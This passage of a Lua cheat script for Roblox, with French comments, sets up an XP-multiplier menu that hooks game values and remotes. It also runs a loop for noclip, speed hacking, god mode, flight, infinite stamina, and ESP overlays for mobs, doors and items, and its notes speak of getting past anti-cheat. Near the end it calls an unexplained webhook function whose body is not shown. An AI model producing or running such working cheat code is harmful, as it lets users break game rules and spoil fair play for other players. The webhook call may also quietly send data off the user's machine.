        Callback = function(st)
            cfg.xp.enabled = st
            if st then
                hookXPValues()
                hookXPRemotes()
                ntf("XP Boost", "x" .. cfg.xp.multiplier .. " XP Activated!", 3)
            else
                ntf("XP Boost", "Deactivated", 2)
            end
            updateXPIndicator()
        end
    })
    
    XPTab:CreateSlider({
        Name = "XP Multiplier",
        Range = {2, 10},
        Increment = 1,
        CurrentValue = 2,
        Flag = "XPMultiplier",
        Callback = function(v)
            cfg.xp.multiplier = v
            updateXPIndicator()
            if cfg.xp.enabled then
                ntf("XP Boost", "Multiplier set to x" .. v, 2)
            end
        end
    })
    
    XPTab:CreateButton({
        Name = "🔍 Scan for XP Values",
        Callback = function()
            hookXPValues()
            hookXPRemotes()
            ntf("XP System", "Deep scan initiated... Check notifications", 3)
            
            -- Afficher ce qui a été trouvé
            wait(2)
            local count = 0
            for _ in pairs(hookedValues) do
                count = count + 1
            end
            ntf("XP Scan", "Found " .. count .. " XP values", 2)
        end
    })
    
    XPTab:CreateButton({
        Name = "🔎 Debug: List All Remotes",
        Callback = function()
            local remotes = {}
            for _, obj in pairs(game:GetDescendants()) do
                if obj:IsA("RemoteEvent") or obj:IsA("RemoteFunction") then
                    table.insert(remotes, obj.Name)
                end
            end
            
            print("=== GAME REMOTES ===")
            for i, name in pairs(remotes) do
                print(i .. ". " .. name)
                if i >= 20 then
                    print("... and more")
                    break
                end
            end
            print("Total: " .. #remotes .. " remotes")
            ntf("Debug", "Check console (F9) for " .. #remotes .. " remotes", 3)
        end
    })
    
    XPTab:CreateButton({
        Name = "📊 Show XP Stats",
        Callback = function()
            ntf("XP Statistics", string.format(
                "Status: %s\nMultiplier: x%d\nBonus XP Gained: %d",
                cfg.xp.enabled and "✅ ACTIVE" or "❌ INACTIVE",
                cfg.xp.multiplier,
                math.floor(cfg.xp.totalXPGained)
            ), 4)
        end
    })
    
    XPTab:CreateButton({
        Name = "🔄 Reset XP Counter",
        Callback = function()
            cfg.xp.totalXPGained = 0
            ntf("Reset", "XP counter reset", 2)
        end
    })
    
    XPTab:CreateParagraph({Title = "ℹ️ How it works", Content = "The system detects XP gains and automatically multiplies them by your chosen multiplier. Works with dungeon completions, mob kills, and most XP sources!"})
    
    XPTab:CreateParagraph({Title = "⚠️ Note", Content = "Some games have server-side XP validation. If XP boost doesn't work, the game may be using anti-cheat."})
    
    ntf("System", "Loaded successfully | All features ready", 4)
end)

-- Auto-update avec surveillance continue
spawn(function()
    while wait(cfg.r.st or 3) do
        uMbs()
        updateMobTrails()
        calculateDangerScore()
        
        for _, mb in pairs(mbs) do
            if not espO[mb] then
                cESP(mb)
            end
        end
        
        -- Auto-Hide check
        if cfg.adv.ah then
            autoHide()
        end
    end
end)

-- Variables auto-jump
local lastJumpTime = 0

-- Main loop
local lUp = tick()
rs.RenderStepped:Connect(function()
    if tick() - lUp < 0.03 then return end
    lUp = tick()

    uRdr()
    uESP()
    updateAudioRadar()

    -- NoClip
    if cfg.m.nc and plr.Character then
        for _, pt in pairs(plr.Character:GetDescendants()) do
            if pt:IsA("BasePart") then
                pt.CanCollide = false
            end
        end
    end

    if plr.Character and plr.Character:FindFirstChild("Humanoid") then
        local h = plr.Character.Humanoid
        local hrp = plr.Character:FindFirstChild("HumanoidRootPart")

        -- Fast Mode (override vitesse)
        if cfg.m.fa then
            h.WalkSpeed = 200
        else
            h.WalkSpeed = cfg.m.sp
        end
        h.JumpPower = cfg.m.jp

        -- God Mode
        if cfg.adv.gm then
            h.Health = h.MaxHealth
        end

        -- Auto-Jump
        if cfg.m.aj and hrp then
            if h.FloorMaterial ~= Enum.Material.Air and tick() - lastJumpTime > 0.6 then
                h.Jump = true
                lastJumpTime = tick()
            end
        end

        -- Fly Mode
        if cfg.m.fl and flyData and hrp then
            local flySpeed = cfg.m.fsp or 60
            local moveDir = Vector3.new(0, 0, 0)
            if uis:IsKeyDown(Enum.KeyCode.W) then moveDir = moveDir + cam.CFrame.LookVector end
            if uis:IsKeyDown(Enum.KeyCode.S) then moveDir = moveDir - cam.CFrame.LookVector end
            if uis:IsKeyDown(Enum.KeyCode.A) then moveDir = moveDir - cam.CFrame.RightVector end
            if uis:IsKeyDown(Enum.KeyCode.D) then moveDir = moveDir + cam.CFrame.RightVector end
            if uis:IsKeyDown(Enum.KeyCode.Space) then moveDir = moveDir + Vector3.new(0, 1, 0) end
            if uis:IsKeyDown(Enum.KeyCode.LeftControl) then moveDir = moveDir - Vector3.new(0, 1, 0) end
            if moveDir.Magnitude > 0 then
                flyData.velocity.Velocity = moveDir.Unit * flySpeed
            else
                flyData.velocity.Velocity = Vector3.new(0, 0, 0)
            end
            flyData.gyro.CFrame = cam.CFrame
        end

        -- Infinite Stamina (Dash/Sprint)
        if cfg.adv.ds then
            for _, child in pairs(plr.Character:GetDescendants()) do
                if child:IsA("IntValue") or child:IsA("NumberValue") then
                    local name = string.lower(child.Name)
                    if string.find(name, "stamina") or string.find(name, "energy") then
                        child.Value = 100
                    end
                end
            end
        end
    end
end)

-- Détection des nouveaux mobs en temps réel
workspace.DescendantAdded:Connect(function(d)
    wait(0.5)
    if iMb(d) and not table.find(mbs, d) then
        table.insert(mbs, d)
        if cfg.e.e then
            cESP(d)
        end
        if cfg.ms.n then
            ntf("New Target", "Detected: " .. d.Name, 2)
        end
    end
    
    -- Détection de nouvelles portes
    if cfg.adv.de and (d:IsA("Model") or d:IsA("Part")) then
        local name = string.lower(d.Name)
        if string.find(name, "door") or string.find(name, "exit") or string.find(name, "gate") then
            if d:IsA("Part") then
                table.insert(doors, d)
            elseif d.PrimaryPart then
                table.insert(doors, d.PrimaryPart)
            end
        end
    end
    
    -- Détection de nouveaux items
    if cfg.adv.ie and (d:IsA("Part") or d:IsA("Model")) then
        local name = string.lower(d.Name)
        local itemNames = {"key", "coin", "battery", "flashlight", "medkit", "tool", "item", "collectible"}
        for _, iName in pairs(itemNames) do
            if string.find(name, iName) then
                local pos = d:IsA("Part") and d.Position or d.PrimaryPart and d.PrimaryPart.Position
                if pos then
                    table.insert(items, {obj = d, pos = pos, name = d.Name})
                    if cfg.ms.n then
                        ntf("Item Found", d.Name, 2)
                    end
                end
                break
            end
        end
    end
end)

-- Nettoyage des mobs supprimés
workspace.DescendantRemoving:Connect(function(d)
    local idx = table.find(mbs, d)
    if idx then
        table.remove(mbs, idx)
    end
    if espO[d] then
        espO[d]:Destroy()
        espO[d] = nil
    end
    if mbTrails[d] then
        mbTrails[d] = nil
    end
    
    -- Nettoyage des portes
    idx = table.find(doors, d)
    if idx then
        table.remove(doors, idx)
    end
    if doorESP[d] then
        doorESP[d]:Destroy()
        doorESP[d] = nil
    end
    
    -- Nettoyage des items
    for i, item in pairs(items) do
        if item.obj == d then
            table.remove(items, i)
            break
        end
    end
    if itemESP[d] then
        itemESP[d]:Destroy()
        itemESP[d] = nil
    end
end)

-- Scan initial des safe zones, portes et items
spawn(function()
    wait(2)
    detectSafeZones()
    detectDoors()
    detectItems()
    ntf("Initial Scan", string.format("Found: %d safezones, %d doors, %d items", #sfZ, #doors, #items), 3)
end)

-- Démarrer le scan XP continu
spawn(function()
    wait(3)
    continuousXPScan()
    ntf("XP System", "Continuous XP monitoring started", 2)
end)

-- Webhook initial
sWH()

print("Advanced Detection System | Initialized")
print("XP Boost System | Ready")